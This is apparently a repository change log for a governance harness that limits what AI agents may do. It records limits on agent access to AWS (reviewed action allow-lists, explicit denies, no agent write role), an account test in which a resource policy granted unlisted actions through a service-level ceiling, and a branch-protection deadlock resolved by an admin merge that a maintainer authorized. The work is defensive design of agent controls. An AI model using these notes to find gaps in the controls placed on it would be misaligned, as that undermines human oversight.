## 2026-12-20 — Correction: no AWS project exists yet; PRD-0042 Stages 2 to 4 paused

The maintainer clarified that the AWS work prepares for future AWS projects and that none is under way.
OPP-0072 and PRD-0042 had recorded a first consumer since 2026-12-03, from a misreading of "we are working on
an AWS project". Both now carry a dated correction. What is shipped stays: `domains/aws`, the compositions, the
`agents/aws-mcp` contract, and wave 1 of the read set are usable when a project arrives. What changes is the
plan: PRD-0042's later stages were gated on real use, so they are paused, and Stage 1's exit condition is
recorded as unmet. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-20 — OPP-0075 filed: bind harness policy to a sandbox that enforces it

The maintainer asked for the fastest value from integrating with OpenShell and NOCA. Four research agents
profiled them and adjacent projects, and the claims that mattered were re-read from the sources. **OPP-0075**
(proposed, design only) recommends an opt-in `agents/openshell` binding built on OpenShell's offline policy
checker, defers NOCA, and records that NVIDIA's skill scanner found nothing to fix in the harness's nine
skills. Nothing was built. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-16 — PRD-0042 accepted; wave 1 admitted; two defects fixed

The maintainer accepted **PRD-0042** and asked for the most efficient way to review wave 1. Because anything
outside the read set is denied already, only admissions need a decision: an assistant nominated 157 of the
1,385 candidates with reasons, and the rest stay denied. The maintainer
admitted all 157 the same day, as a whole list. The snapshot they were checked against is committed beside them.

Two defects are fixed. The `agents/aws-mcp` README told projects to use the full agent policy as the
permissions boundary as well; a boundary must be a managed policy, limited to 6,144 characters, so that worked
only up to about 30 actions. The boundary is now its own template holding the allow statement alone
(`module.yaml` lists it as an optional artifact). And `validate-list-completeness.sh` accepted any mention of a
module's path in `SUMMARY.md` as its navigation row, so OPP-0072's entry masked a missing `aws-mcp` row; checks
6 and 7 now require the README link, with a regression test. Generalized in
`docs/knowledge/shared-observations.md`.

## 2026-12-13 — `agents/aws-mcp` contract shipped (PRD-0042 Stage 1, first PR)

First build PR for **PRD-0042**. Adds the `agents/aws-mcp` module (experimental, declared Tier 1 with an equal
ceiling): a required posture at `docs/aws/aws-mcp-posture.md`, sensitive paths on the posture, the agent's
policy documents, the attestation, MCP client configuration, and the host binding, and a companion rule asking
for a risk or decision record when they change. Adds the posture and risk-register templates, four reference
IAM documents (agent policy, agent trust, human-role trust, human-role exclusions), an AWS MCP Server section
in the tools template, the 141-action deny set, and the `harness-aws` skill, which `domains/aws` now also
recommends (its `module.yaml` changed for that one line). Every claim but the companion rule is Asserted-only
and each shipped file says so.

Three things are deliberately unfinished. The reviewed read set has candidates for wave 1 and no admitted
action, because admission is a person's decision that has not been taken; the reference agent policy carries a
placeholder for its allowed actions. The optional service control policy template is not included. And the
template policy as written has not been run in an account. A fact recorded on 2026-12-03 was found wrong and
corrected in OPP-0072 and PRD-0042: the proxy's current version was given as 1.6.3 when it was 2.0.0. The
module's proxy floor is 1.8.0. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-13 — Two AWS starter compositions

Second build PR for **OPP-0074**. Adds `aws-serverless-api-typescript` (TypeScript API service and
event-driven functions, document and object storage) and `aws-container-service-python-postgres` (Python API
service with a relational database), both selecting `domains/aws` and `delivery/production-saas`. A new AWS
project can now start from a composition. Neither has a sample project, so they are validated for structure,
module graph, tiers, and sensitive-path coverage only. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-13 — `domains/aws` shipped: the harness can recognize and onboard an AWS project

First build PR for the accepted **OPP-0074**. Adds the `domains/aws` provider overlay (experimental): an
account inventory as its required artifact, sensitive paths on AWS infrastructure definitions, build and
deploy specs, and IAM policy documents, a companion rule asking for a risk, decision, or inventory record when
they change, and review gates that keep long-lived keys out of the repository and keep agents from applying
infrastructure. Adds three templates under `platform/templates/aws/`, and AWS signals and findings to the
`harness-onboarding` assessment, which reads the repository and never an account. The module declares Tier 4
and leaves `infra/`, `deploy/`, and `terraform/` with `delivery/production-saas`, so a low-criticality project
can activate it; this was tested on a throwaway manifest. Counts: profile modules 54 → 55, all modules
64 → 65, templates 98 → 101. Compositions follow in a second PR, and the `harness-aws` skill ships with
PRD-0042 Stage 1. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-07 — OPP-0074 accepted; the reviewed read set now targets the whole AWS catalog, ranked

Two maintainer decisions. **OPP-0074** (AWS project awareness) is accepted and is built directly from its
record in two PRs, starting with the Tier 5 criticality question. And the assistant's reviewed read set in
**PRD-0042** no longer stops at five services: it targets the entire AWS catalog (473 services on this date),
ranked from most to least used and reviewed in that order. AWS publishes no usage ranking, so the order comes
from a public proxy, 30 days of npm downloads for each service's SDK client package, with its biases stated.
The work is split into five waves; wave 1 is the top 25 services and about 77% of measured use. The PRD
states the cost: the full catalog is months of human review and a queue that keeps growing. Nothing is built.
Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-04 — OPP-0074 filed: AWS project awareness; and the first consumer will run assistants against AWS

The maintainer confirmed two things. AI assistants will call AWS in the first consumer project, which answers
the question PRD-0042 left open, so all four of its stages apply. And the harness must be able to instantiate,
assess, and onboard any AWS-based project, which nothing in the catalog does today. **OPP-0074** (proposed)
covers the second: a `domains/aws` provider overlay with an account inventory as its required artifact, AWS
signals and findings in the onboarding assessment, two starter compositions, and templates and a skill shared
with PRD-0042. Assessment reads a repository and never an account. Nothing is built. Generalized in
`docs/knowledge/shared-observations.md`.

## 2026-12-03 — PRD-0042 filed: the AWS binding, built in four stages

**PRD-0042** (proposed) promotes the accepted OPP-0072. It does not restate the design; it stages the build:
the posture contract and reference policies first with no validator, then the policy generator and repo-mode
validator, then the Claude Code host binding, then live mode and its attestation. Each stage must be used by
the first consumer before the next starts, and each states which claims are checked and which are only
asserted. Account tests need the maintainer's go-ahead each time. The proxy's new multi-profile parameter is
refused by the binding. Nothing is built. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-03 — OPP-0072 accepted: the AWS binding has a first consumer

The maintainer accepted **OPP-0072**. The record had been parked on its own condition, that no AWS consumer
existed; an AWS project is now under way. Acceptance covers the direction and promotion to a PRD, and not the
untested parts: only the agent-role policy has been exercised, by hand. On the day of the decision the managed
server's tool listing was re-read and is unchanged; the proxy's new multi-profile parameter is recorded as
something the PRD must test against the credential-isolation rule; the condition keys, the audit event shape,
and the action snapshot were not re-read. The PRD is not yet filed. Generalized in
`docs/knowledge/shared-observations.md`.

## 2026-12-03 — OPP-0073 filed: post-quantum cryptography as a governed migration

The maintainer asked for post-quantum cryptography to be added as a technology to assess, with an AWS project
under way. **OPP-0073** (proposed) answers with a design-only record: an opt-in cross-cutting overlay,
`management/crypto-agility`, whose required artifacts are a cryptographic inventory and a consumer-declared
migration posture, checked for shape by a validator and kept current by companion rules on cryptographic
surfaces. The harness would not implement, select, or evaluate cryptography. The record marks each external
fact by how it was read; most are below primary level and must be re-read before a PRD cites them. Nothing is
built. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-11-19 — OPP-0072: second account test; the ceiling becomes action-level

A second test in the sandbox account, authorized by the maintainer, exercised the third revision's agent-role
policy by hand. The explicit denies held against resource-policy and trust-policy grants, undeclared services,
and another region. The test also confirmed the residual the record had stated: with a service-level ceiling,
a resource policy naming the role's session granted unlisted actions even with a permissions boundary
attached. Listing the reviewed actions in the ceiling closed it, so **OPP-0072** (still proposed) now makes the
action ceiling the default and the service ceiling a fallback for read sets too large for one policy. Size
limits were confirmed at 6,144 characters (managed) and 10,240 (inline role). The generator, validator,
credential isolation, and write path remain untested. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-11-18 — ADR-0021: the merge gate on `main` is CI, not code-owner review (+ the PR #244 administrator bypass, recorded)

Files and accepts **ADR-0021**. Branch protection on `main` required one approving review from a code owner;
`.github/CODEOWNERS` names `@unclenate` on `*` and specifically on `/platform/validators/` and
`/docs/knowledge/`; `@unclenate` is the only maintainer; and GitHub does not permit a PR's author to approve
their own PR. The three together made every maintainer-authored PR structurally unmergeable through the
normal path.

**Recording the bypass this surfaced.** PR #244 (`harden(validators)`: cloud-identifier redaction class,
merged `3f53adc`) passed all ten required checks and reported `BLOCKED` / `REVIEW_REQUIRED` with zero
recorded reviews. The maintainer attempted an approval; GitHub recorded nothing, because author
self-approval is not an action the platform offers. The merge completed via `gh pr merge --admin`, possible
because `enforce_admins` is `false`. That bypass was explicitly authorized by the maintainer after the
deadlock was explained, and this entry is the audit trail for it — owed from that merge and paid here.

**The change.** `required_approving_review_count` 1 → **0** and `require_code_owner_reviews` true → **false**
on `main`. All ten required status checks, `strict` (branch up to date), required conversation resolution,
and the force-push and deletion prohibitions are retained unchanged — verified field-by-field against a
pre-change snapshot of the full protection object, which showed those two fields as the only differences.
`CODEOWNERS` is deliberately untouched: `@unclenate` is still auto-requested on every PR, now advisory
rather than blocking, so restoring the requirement is one setting flip once a second reviewer exists.

**Why not the literal one-field change.** Dropping the count to 0 while leaving `require_code_owner_reviews`
set keeps GitHub demanding a CODEOWNERS approval on any PR touching an owned path, independent of the count —
the deadlock would have survived while the configuration read as resolved. Recorded in the ADR as a rejected
alternative, not a silent widening of scope.

**What this does not change.** `AGENTS.md`'s operating discipline is untouched and now carries the whole
pre-merge human gate: explicit human instruction before any commit, push, or PR, and explicit PR-named
authorization for every merge to `main`. The kernel's `reviewGates` line ("validator success never replaces
ownership review") remains correct guidance for consumers, who typically have more than one maintainer; the
ADR is the record that the platform repository cannot mechanically honour it while it has exactly one. The
tradeoff is stated plainly in the ADR: required checks are now load-bearing, so a CI coverage gap is a merge-
gate gap, and any future `--admin` merge means a *required check* was overridden — materially more serious
than the gate this retires, and itself a change-log event.

Distillation: a `shared-observations.md` record on unsatisfiable gates inverting into routine bypass, on
treating a reported-but-absent authorization as evidence about the gate rather than the operator, and on
verifying that a one-field change achieves its stated purpose. No validator or count surfaces affected.

**Amended the same day — the decision is only half-applied, and the ADR now says so.** `main` is gated by
**two** independent GitHub systems: classic branch protection (changed) and the repository ruleset `Default`
(id `16503818`, `enforcement: active`, target `~DEFAULT_BRANCH`), whose own `pull_request` rule still
declares `required_approving_review_count: 1` (unchanged). GitHub applies the most restrictive, so PR #245 —
the PR carrying this ADR — passed all eleven checks and was still `BLOCKED` / `REVIEW_REQUIRED`. The § 10
label for ADR-0021's Decision is therefore **Asserted-only** until the ruleset is changed to match. The
error is worth naming because it is this repo's own recurring class: the change was verified by **reading
back the field written**, not by **attempting the gated action** — a read-back confirms a write, never an
outcome. ADR-0021 gains an Implementation status section, a two-surface Watch condition, and a restore
recipe carrying the full pre-change protection state (the session-local backup file is not durable).

**Also found, and left open:** the same ruleset enforces `required_signatures`. The maintainer's commits
verify (`3f53adc`); agent-authored commits in this session do not (`0a158e0` is unsigned, and the working
copy has no `user.signingkey`), so an agent-authored PR cannot satisfy that rule either — independently of
the review question, and arguably a stronger reason to retain a bypass path than the rule ADR-0021 retires.
Decision deferred to the maintainer: configure signing for agent commits, relax the rule for them, or accept
an administrator merge per agent-authored PR.

## 2026-11-18 — Redaction scan gains a cloud-identifier class (BLOCK): AWS account ids and ARNs

Extends `validate-knowledge-redaction.sh` with a third pattern class ahead of any work against a live
cloud account. The two existing classes are **corpus**-based — they guard a list of known consumer names.
Evidence harvested from a cloud account leaks through a channel no name list can cover: a 12-digit account
id or an ARN identifies the account and names its resources **without ever naming the consumer**, and there
is no name to list in advance. OPP-0072 is the forcing case — its account-test observations are written into
OPP and PRD records, and the record itself notes that a denied call's error text carried a queue name.

**Posture is BLOCK, unconditionally — the deliberate asymmetry.** The name classes stay WARN (a consumer
codename has legitimate uses in doctrine, which is why OPP-0036 shipped warn-then-redact). A live account id
or customer ARN has no legitimate doctrine use, so it fails with or without `--block`. Every documented
placeholder form is allow-listed by value, so example policies still write freely:  AWS's published example
account ids (the `1234…` and repeated-quad families, all-zeros), AWS-owned policy ARNs
(`arn:aws:iam::aws:policy/…`, public identifiers rather than customer data), and template tokens (`<…>`,
`${…}`, `[[…]]`, `PLACEHOLDER`, `ACCOUNT_ID`, `AWS::AccountId`). The escape hatch for a judged-safe
identifier is the existing `.knowledge-redaction-ignore`.

**Scope widened to the design corpus.** The class is scanned on the two watched knowledge files *and* on
ADR / OPP / PRD / diagrams / roadmap, because harvested account evidence lands in opportunity records, not
only in the knowledge ledger. The name classes' split (full denylist on knowledge files, sensitive-only on
the corpus) is unchanged.

**Four design decisions worth recording, three of them found by testing rather than reasoning.**
(1) **Anchored, per-token matching.** The account-id pattern requires a non-digit on both sides, so a
13+-digit run — a millisecond epoch — is not a hit; an unanchored `[0-9]{12}` would match inside any longer
number and make the class unusable. This is OPP-0071's anchoring lesson applied at the token level.
(2) **The ARN pattern captures the whole ARN, not its prefix.** A prefix-only match was the first
implementation and it false-positived on AWS-owned policy ARNs and template ARNs, because the matched token
carried no context for the placeholder filter to judge. Caught by a scratch fixture pass before the unit
tests were written. (3) **The ARN pattern requires the full ARN *shape*, not the recognizable prefix.** The
first corrected version matched `arn:aws:` plus any non-whitespace, which fired on prose that *discusses*
ARNs — including this change's own distillation entry, caught by the validator's dogfood test. A bare
partition prefix carries no account id and no resource name and is structurally incapable of leaking, so the
pattern now demands partition / service / region / account / resource. The class must point at identifiers,
not at vocabulary; the fix belonged in the pattern, not in the prose. (4) **Bare `example` is deliberately
NOT allow-listed.** A real bucket or queue can carry the word, so allow-listing it would launder a live
resource name; the class fails closed and the author writes the template form instead. Placeholder judgement
is made per matched **token**, never per line, so a documented example sitting beside a live identifier
cannot shield it.

Thirteen tests added, covering both directions, the two laundering shapes, and the prose-prefix case. Each new guard was
mutation-verified against the live validator: unanchoring the account-id pattern, reverting the ARN pattern
to prefix-only, letting a placeholder stop the search, re-adding bare `example`, and disabling the blocking
exit each break exactly the test that guards them (1, 2, 1, 1 and 7 failures respectively). Full suite 295
runs / 1061 assertions / 0 failures; `bash -n` clean (shellcheck runs in CI — not installed locally, and
installing it is Tier 4). **No validator count change — extends an existing validator; stays 27.**
Reconciled the two surfaces that described the old behaviour (`platform/validators/README.md`, the
`harness-governance` SKILL.md bullet) and the dogfood test's stated contract, which previously claimed the
validator "must always exit 0" — now true only of the name classes. Distillation: a `shared-observations.md`
record on corpus-based vs pattern-based leak channels and placeholder laundering; this entry is its
audit-trail satisfier.

Not done here, and flagged rather than assumed: this guards what reaches the **repo**, not what reaches
**model context** during a session, and it does not address the authorization question for touching a
customer account at all.

## 2026-11-19 — OPP-0062 and OPP-0066 deferred

The maintainer deferred two parked proposals after a review of each. **OPP-0062** (A2A Agent Card descriptor
layer): the bus has no descriptors to align, the record's confirmed field list is the older card shape, one
citation does not support its claim, and no consumer reads cards. **OPP-0066** (accessibility overlay): the
design is sound, but the overlay it copies has no adoption and no consumer has committed to this one; a wrong
module path in the record was corrected. Each record carries a hold review and the condition for revisiting.
Status changed from proposed to deferred on all index surfaces. Generalized in
`docs/knowledge/shared-observations.md`.

## 2026-11-19 — OPP-0072: write path and starter read set decided

Two maintainer decisions recorded in **OPP-0072** (still proposed). The write path stays as the third revision
drafted it: agents propose AWS changes and a reviewed pipeline applies them. A search of the repo found no
existing mechanism, built or proposed, by which a person approves an agent's action over a channel the agent
cannot reach, so none is adopted; the `agents/acp` proxy's Tier 5 refusal is reused as the in-session stop.
The reviewed read set will ship as a starter set for a few common services that consumers extend. Generalized
in `docs/knowledge/shared-observations.md`.

## 2026-11-17 — OPP-0072: third revision of the design

Redrafts **OPP-0072** (still proposed; confidence still low) to answer the second adversarial review. The
second revision allowed whatever AWS labels List or Read, relied on implicit denies, gated writes on a person
assuming a role, and checked a committed policy with a canary list. The third revision changes four things:

- The allow-list is inverted: only actions a person has reviewed are allowed, inside services the posture
  declares. AWS's access-level label proposes candidates and admits nothing.
- The limits are explicit denies: a service ceiling and an agent deny set that hold against grants made from
  the resource side.
- No write role is connected to the agent. Writes go through a reviewed pipeline or a specified human-assumed
  role, and the agent's environment may resolve only the agent role.
- The policy is generated and the validator compares; it does not interpret IAM policy. Lowering the tier of
  `aws___run_script` needs declared isolation, a current live-check attestation, and host script capture.

Enforcement is now labeled per part. The design is untested: no policy has been generated and nothing has been
run under the proposed role, and the record lists what a repeat account test must cover. No status change;
index rows updated to match. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-11-17 — OPP-0072: account-test observations and a second adversarial review

Updates **OPP-0072** (still proposed; confidence lowered to low) with a test in an unused sandbox AWS account
and the findings of a four-reviewer adversarial pass run on the result. The test was authorized by the
maintainer; its tool calls ran under a dedicated read-only role, setup and teardown ran as an administrator
user, and the test resources were deleted.

Observed: `aws___run_script` calls are recorded by CloudTrail as management events (AWS's sample shows a data
event); the submitted script and its result are redacted; each event lists downstream request IDs that join to
ordinary API events carrying the MCP service principal, and the allow or deny outcome appears only there; one
of the four calls, to a read-only tool, left no record; the authenticated tool listing matches the
unauthenticated one. AWS's documentation and the observed service disagree on four points, recorded in the OPP.

The review corrected overstatements in the first write-up of the test and several factual claims in the
record (the `call_aws` removal date, the number of metadata booleans, a false statement about
`agents/openclaw`'s tier ceiling, and the sourcing of AWS's statements about its condition keys). It also found
design defects, recorded in the OPP as findings to resolve before acceptance: the human write gate is not yet
a gate; the allow-list rule fails open on actions AWS labels Read; the limits are implicit denies; and the
validator cannot vouch for the deployed role. The proposal's eight parts are unchanged; no status change.
Generalized in `docs/knowledge/shared-observations.md`.

## 2026-11-17 — File OPP-0072 (proposed): govern agent access to AWS through the AWS MCP Server

Files **OPP-0072** (proposed, held at the gate). The record was rewritten on its filing branch, before merge,
after a three-reviewer adversarial pass overturned the first draft. That draft proposed a `domains/aws` module
with a per-operation tier-policy YAML built around a generic `call_aws` tool; the review found AWS had removed
that tool on 2026-08-31, that nothing would have enforced the YAML (Asserted-only, not the Half-enforced it
claimed), that its verb-prefix classification failed open, and that the module failed `validate-trust-tier.sh`
on its own sensitive paths.

The corrected proposal: AWS's official [`agent-toolkit-for-aws`](https://github.com/aws/agent-toolkit-for-aws)
centers on the managed AWS MCP Server, whose only API-executing tool (`aws___run_script`) takes one free-form
Python string. An agent host therefore sees opaque code and cannot classify operations, and AWS offers no
per-call human approval. AWS's MCP condition keys mark only requests made through the server, not CLI, SDK or
shell use of the same credentials, so they are a backstop and not the anchor. The OPP proposes a binding in the
reference-tool posture of `agents/acp` (PRD-0037 / PRD-0038), anchored in a dedicated agent role with
unconditional limits: an agents-family module `platform/agents/aws-mcp/`; a
declared posture artifact; reference permission-boundary templates (default deny, allow-list from AWS's
access-level metadata, a curated never-allow set, writes through a separate human-assumed role, one role per
environment); flat tool tiering in which `aws___run_script` takes the tier of its credentials and is never
lowered on script content; a conformance validator that checks the declared policy against the never-allow set;
governed off-switches; and governance of what the toolkit installs on the agent side. The binding is
Asserted-only until the conformance validator and its canary tests exist. **Design-only** — acceptance promotes
to a PRD with staged implementation PRs. A same-day verification pass settled the allow-list data source, the never-allow action names, the limits of
the condition keys and the trust-tier mechanics; audit capture remains unverified and needs a real AWS account.

Distillation: a `docs/knowledge/shared-observations.md` record (opaque-code tools leave nothing to classify at
the host seam; a policy file is a control only with an engine and a test; verify a vendor's live surface before
designing against it). This change-log entry is its audit-trail satisfier.

## 2026-11-17 — Accept + implement OPP-0071 OPP-direct: anchor the module-catalog-mirror checks (8/9/11) to the enumeration

Accepts **OPP-0071 OPP-direct** and ships the fix in the same PR. `validate-list-completeness.sh` checks 8/9/11
no longer use the unanchored whole-file `grep -qF` that let a prose mention or an in-row cross-reference stand in
for a module's catalog row. **Checks 8/9:** a new `assert_cell_listed` helper requires the `<category>/<name>`
slug to appear as the first backtick-bounded token of a table **cell** (after a `|` cell boundary or a `+`
multi-module separator) — cell-anchored rather than row-leading because the discovery rubric lists modules in the
answer column, sometimes `+`-joined. **Check 11:** now reuses check 12's module-column extraction and asserts an
**exact** whole-value match against it, making checks 11+12 a true bidirectional set-equality over one extracted
set and closing the `base` ⊂ `kernel/base` substring mask; if no module-column cell parses (a differently-shaped
consumer `HARNESS.md`), 11–12 skip rather than false-fail. One discovery entry (`architectures/agentic-ui`,
previously buried in a prose parenthetical) was **normalized to a structural `+` listing** so the anchor covers
it — a selectable module should be listed, not merely mentioned. Added three prose-resistance tests (catalog
prose/cross-reference, discovery cross-reference, HARNESS substring mask) plus a `+`-separator positive control;
the four mutation deletions that previously passed 635/635 green now each fail, the single-mention control still
fails, and the full suite is 282 runs / 1020 assertions / 0 failures (live validator 638; shellcheck clean). No
validator count change — extends existing checks; **stays 27**. Checks 10 and 12 were already correctly anchored
and untouched. Reconciled the governance docs the fix makes accurate: `docs/operating-principles.md` § 3
refinement (a) now describes the real per-surface anchors and its "token unique to the enumeration" claim is
**true-on-disk** rather than asserted (closing the inverse-overclaim OPP-0071 flagged), a new refinement (d)
records *a mechanization is only as strong as its proven anchor*, and the § 3 "Last updated" trail + the
`harness-governance` SKILL.md checks-8–12 description are updated. Distillation: a `shared-observations.md`
implementation record (per-surface anchor shape, content-normalization-as-part-of-the-fix, shared extraction,
decoy fixtures); this change-log entry is its audit-trail satisfier.

## 2026-11-17 — File OPP-0071 (proposed): anchor the module-catalog-mirror checks (8/9/11) to the enumeration

Files **OPP-0071** (proposed, held at the gate) from an adversarial pass over the OPP-0067/0068/0069
mechanization. Finding: checks 8/9/11 of `validate-list-completeness.sh` match with `assert_contains`'s
unanchored, whole-file `grep -qF`, so each passes whenever the module slug (8/9) or bare name (11) appears
**anywhere** in the target file — including prose — not when the capability-bearing catalog/active-module row
is present, re-creating the OPP-0055 prose-masking false-negative the anchored checks (1–3) and the
backtick-table-scoped check 10 were built to avoid. Mutation-test-verified against the live validator on `main`:
deleting the `management/privacy-by-design` onboarding-catalog row — making the module unselectable, the exact
capability regression check 8's comment names — passes 635/635 green because four prose mentions survive; the
`HARNESS.md` `base`/`kernel/base` active rows mask the same way under check 11. 27 of 54 modules recur in prose.
Two coupled § 3 doc-honesty gaps are now live on `main` since #238: refinement (a)'s claim the slug anchor is
"unique to the enumeration per OPP-0055" is false on disk (the inverse-overclaim class #232 fixed, re-created in
the principle layer), and refinement (c) ranks the machine-consumed allow-list highest-severity while check 8
guarding it is the weakest of the five. The test suite has prose-resistance tests for every anchored check and
none for 8/9/11. Proposed fix (design-only): row-anchor the three greps the way check 10 already does (reuse
check 12's column extraction for check 11, making 11+12 a true column set-equality), add the three missing
prose-resistance tests, and reconcile the § 3 claims — no count change (extends existing checks; stays 27).
Check 10 and check 12 are correctly anchored and out of scope. This change-log entry is the audit-trail
companion satisfier for the paired `docs/knowledge/shared-observations.md` distillation record.

## 2026-11-16 — Accept + implement OPP-0070: promote the module-catalog-mirror mechanization into operating-principles § 3

Accepts OPP-0070 **OPP-direct** and makes the § 3 edits in the same PR (collapsing the OPP-0037 → § 10 two-PR
recipe to one, since the scope was settled and the edit is prose-only). Two changes to
`docs/operating-principles.md` § 3: **(1)** the active-module-catalog propagation bullet (line 63) is
reconciled to state that the five-surface propagation is now **machine-enforced** by
`validate-list-completeness.sh` checks 8–12 (OPP-0067/0068/0069), closing the § 10-inward **understatement**
where the doc read the propagation as honor-system after we mechanized it (the inverse of the overclaim class #232
fixed); **(2)** the mirror-drift law bullet is extended with the **module-catalog mirror as its second,
richer worked instance** (alongside the status-parity one), carrying the three crystallized refinements — a
multi-surface mirror mechanizes into a *family* of per-surface checks (each with its own anchor + authorship);
a bidirectional mirror's two directions have *asymmetric drift-frequency by triggering-edit* (add-rot eager,
remove-rot declinable); and a mirror's severity is set by *what its surface governs*, not its format
(a machine-consumed allow-list drifting is a capability regression). The § 3 "Last updated" trail records the
promotion per the file's own convention. No validator/code change — principle-layer prose only; this
change-log entry is the companion satisfier for the `operating-principles.md` edit. Completes the
destination-side promotion of the five per-PR `shared-observations.md` records this cycle produced.

## 2026-11-16 — File OPP-0070: promote the module-catalog-mirror mechanization into operating-principles § 3

Files OPP-0070 (`proposed`, design-only — no code change) proposing the destination-side promotion of this
cycle's five `shared-observations.md` records into `operating-principles.md` § 3. The per-PR PRD-0004
distillation was already satisfied (one record per PR #230/#233/#234/#235/#236, each CI-validated), but § 3
— the durable principle layer — has not caught up to the mechanization it motivated and is now **understated
about its own enforcement**: line 63 still states the five-surface module-catalog propagation as a manual
"in the same pass" obligation when OPP-0067/0068/0069 mechanized it (checks 8–12, bidirectional), and line
70's "mechanize the reconciliation" law cites only `validate-status-parity` while the module-catalog mirror
is now a second, richer worked instance. The line-63 gap is the **inverse of the overclaim class #232 fixed**
(§ 10 applied inward — the doc now under-states what the harness enforces). OPP-0070 proposes reconciling
line 63 and extending line 70 with the three crystallized refinements (multi-surface mirror = a family of
per-surface checks by anchor + authorship; bidirectional directions have asymmetric drift-frequency by
triggering-edit; severity set by what the surface governs, not its format). Filed proposed, not OPP-direct,
because § 3 is a governance entrypoint and promotion to it is maintainer-gated (the OPP-0037 → § 10 two-PR
recipe: design-only OPP, then a half-day section-impl PR with its change-log/ADR companion). Index surfaces +
PRD-0004 distillation observation in the same commit.

## 2026-11-16 — Accept + implement OPP-0069: check 12, the reverse HARNESS.md parity (listed ⇒ active)

Accepts OPP-0069 **OPP-direct** and ships **check 12** of `validate-list-completeness.sh`, completing the
`HARNESS.md` ⇄ `harness.manifest.yaml` parity as a bidirectional set-equality. Where check 11 (OPP-0068)
asserts `active ⇒ listed`, check 12 asserts `listed ⇒ active`: every module named in the `HARNESS.md`
Active Modules table must be active in the manifest, so a module deactivated in the manifest but left in
the doc can no longer silently overstate active governance. The one open bias (column-anchoring) resolved
cleanly: extract the module name from **field 3 under `awk -F'|'`** (leading pipe empties field 1) and
**filter to rows whose module column contains a backtick** — which skips the header and separator rows and
ignores the purpose column's incidental backticks in one stroke, since only real module rows carry a
backtick-quoted name in column 2. The reverse pass shares check 11's guard and its once-computed active set,
and runs for consumers too. Disk-verified: the live pair is in perfect bidirectional parity (9 listed = 9
active). Integration coverage: the complete fixture exercises both directions + a reverse-drift test
(`ghost-mod` listed but inactive → exit 1); 23 list-completeness cases, 0 failures; 632 live assertions.
Extended the existing reconciler → count stays 27. Validator/skill descriptions updated; OPP-0069 flipped to
accepted with status surfaces reconciled; PRD-0004 distillation observation (the backtick-filter table-column
extraction idiom) in the same commit.

## 2026-11-16 — File OPP-0069: tighten check 11 with the reverse direction (listed ⇒ active)

Files OPP-0069 (`proposed`, design-only — no code change) capturing the micro-tightening OPP-0068's
Disposition/Risks explicitly named. Check 11 (OPP-0068) gates `active ⇒ listed` — every module active in
`harness.manifest.yaml` appears in `HARNESS.md` Active Modules. OPP-0069 proposes the reverse,
`listed ⇒ active`: every module *listed* in the `HARNESS.md` table must be active in the manifest, so a
module **deactivated** in the manifest but left in the doc can't silently overstate active governance —
making the `HARNESS.md` ⇄ manifest pair a bidirectional set-equality. Filed proposed rather than
OPP-direct because the drift is low-frequency and deliberate (deactivation is a rare intentional edit,
unlike the add-a-module rot the available-catalog surfaces suffer — the #232 / `interview-driven` failure
mode), so the maintainer may reasonably decline or defer; and because one real implementation bias remains
(the reverse parser must anchor on the module column, not a whole-row backtick scan — the purpose column
carries incidental backticks). Would extend check 11, no new validator (count stays 27). Index surfaces +
PRD-0004 distillation observation in the same commit.

## 2026-11-16 — Accept + implement OPP-0068: complete the module-catalog mirror (checks 10–11 of validate-list-completeness)

Closes the two surfaces OPP-0067 deferred, completing the five-surface module-catalog mirror the `CLAUDE.md`
propagation reflex names. Accepts OPP-0068 **OPP-direct** and ships both checks (the deferred follow-on is the
same validator, so it builds cleanly on `main` now that #233 landed). **Check 10 — README Module System
table:** an available-catalog surface, but one that lists modules by **leaf name** inside category-grouped
rows, so it anchors on the backtick-bounded leaf (leaves disk-verified unique across the 54 profile modules),
scopes the search to the family-row block, and degrades to a skip if that block is absent (copy-mode consumer
safety). **Check 11 — HARNESS.md Active Modules:** the inverse of checks 8–10 — not "every disk module is
cataloged" but **manifest-relative** parity, asserting every module active in `harness.manifest.yaml`'s
`modules:` block is reflected in `HARNESS.md`; dependency-free awk extraction of the flat block, guarded on
the `## Active Modules` section. Unlike the platform-only catalog checks, **check 11 runs for consumers too**
(a consumer has both a manifest and a `HARNESS.md`), gating their active-module doc parity — the first of the
module-catalog checks that is consumer-valuable rather than a consumer no-op. Forward direction only
(active ⇒ listed); the reverse (a stale `HARNESS.md` row) is a noted later tightening. Extended the existing
reconciler rather than new-validator → count stays 27; no catalog-count churn. Integration coverage: a
complete-fixture pass exercising both surfaces + a drift test per surface + absent-surface no-op tests
(README-without-table, HARNESS-without-Active-Modules). 620 live assertions. Validator/skill descriptions and
the PRD-0004 distillation observation updated.

## 2026-11-11 — Accept + implement OPP-0067: module-catalog parity as checks 8–9 of validate-list-completeness

Accepts OPP-0067 **OPP-direct** (same PR as the filing) and ships the implementation. Disk-grounding the
three biases the record flagged resolved them: the five catalog surfaces split by anchor convention —
`discovery-to-composition.md` (54/54 full `<category>/<name>` slug) and `harness-onboarding/SKILL.md`
(53/54 full slug) share a clean, unique slug anchor; `README.md`'s Module System table uses leaf names in
category-grouped rows; `HARNESS.md` Active Modules is manifest-relative (a subset). The two surfaces #232
actually hand-fixed are the two clean-slug ones, so this gates **those**: two checks appended to
`validate-list-completeness.sh` (profile module → onboarding catalog + discovery matrix), full-slug-anchored
and existence-guarded (a consumer lacking the platform-only surfaces is a vacuous no-op). Extended rather
than new-validator → validator count unchanged (27); no catalog-count churn. The README leaf-in-category
anchor and the `HARNESS.md` manifest-relative check are a documented deferred follow-on (README never
drifted — 54/54 by leaf — so the deferral is low-risk). **Live fix:** grounding the SKILL.md check surfaced
that `management/interview-driven` (a `beta` overlay on disk since 2026-06-26) was absent from the onboarding
catalog — a shipped module unselectable by a conforming onboarding pass, a third drift instance #232 missed —
so its catalog row was added in the same pass (SKILL.md → 54/54). Integration coverage: a complete-fixture
pass exercising both surfaces + a drift test per surface + an absent-surfaces no-op test (18 list-completeness
cases, all green; 554 live assertions). Validator/skill descriptions (`harness-governance` SKILL,
